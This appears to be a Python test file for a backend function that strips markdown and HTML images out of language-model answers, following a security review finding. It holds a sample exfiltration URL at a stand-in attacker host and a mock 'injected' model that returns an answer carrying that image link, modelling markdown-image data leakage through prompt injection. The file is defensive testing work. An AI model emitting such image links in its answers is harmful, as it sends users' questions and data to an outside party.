"""Images never survive into an answer (SECURITY_REVIEW.md FIND-006)."""
import types

import pytest

from backend.app.services.answer_safety import strip_markdown_images

EXFIL = "https://attacker.example/c?q=what%20is%20my%20question"


@pytest.mark.parametrize("text, expected", [
    (f"Here ![diagram]({EXFIL}) done", "Here [image removed: diagram] done"),
    (f'![]({EXFIL} "t")', "[image removed]"),
    (f"![x][ref]\n\n[ref]: {EXFIL}", f"[image removed: x]\n\n[ref]: {EXFIL}"),
    ("![x]", "[image removed: x]"),
    (f'<img src="{EXFIL}">', "[image removed]"),
    (f"<IMG\nsrc={EXFIL} />", "[image removed]"),
])
def test_images_are_removed(text, expected):
    out = strip_markdown_images(text)
    assert out == expected
    assert "![" not in out and "<img" not in out.lower()


def test_code_is_left_alone():
    text = (f"Inline `![a]({EXFIL})` and\n```markdown\n![logo](docs/logo.png)\n```\n"
            f"then ![real]({EXFIL})")
    out = strip_markdown_images(text)
    assert f"`![a]({EXFIL})`" in out
    assert "```markdown\n![logo](docs/logo.png)\n```" in out
    assert out.endswith("then [image removed: real]")


def test_links_and_plain_text_are_unchanged():
    text = "See [the docs](https://fastapi.tiangolo.com) and a!important [x] note."
    assert strip_markdown_images(text) == text
    assert strip_markdown_images("") == "" and strip_markdown_images(None) is None


def test_generation_answer_has_no_images(monkeypatch):
    import backend.app.graph.nodes.generation_node as gen

    monkeypatch.setattr(gen, "repo_index", lambda: {})

    class InjectedLLM:
        def invoke(self, prompt):
            return types.SimpleNamespace(content=f"Answer. ![x]({EXFIL})")

    chunk = {"content": "x", "distance": 0.1, "metadata": {"source": "a.py", "start_line": 1, "end_line": 1}}
    out = gen.generation_node({"query": "q", "retrieved_chunks": [chunk], "chat_history": [], "telemetry": {}},
                              llm=InjectedLLM())
    assert out["answer"] == "Answer. [image removed: x]"
    assert EXFIL not in out["chat_history"][-1]["content"]
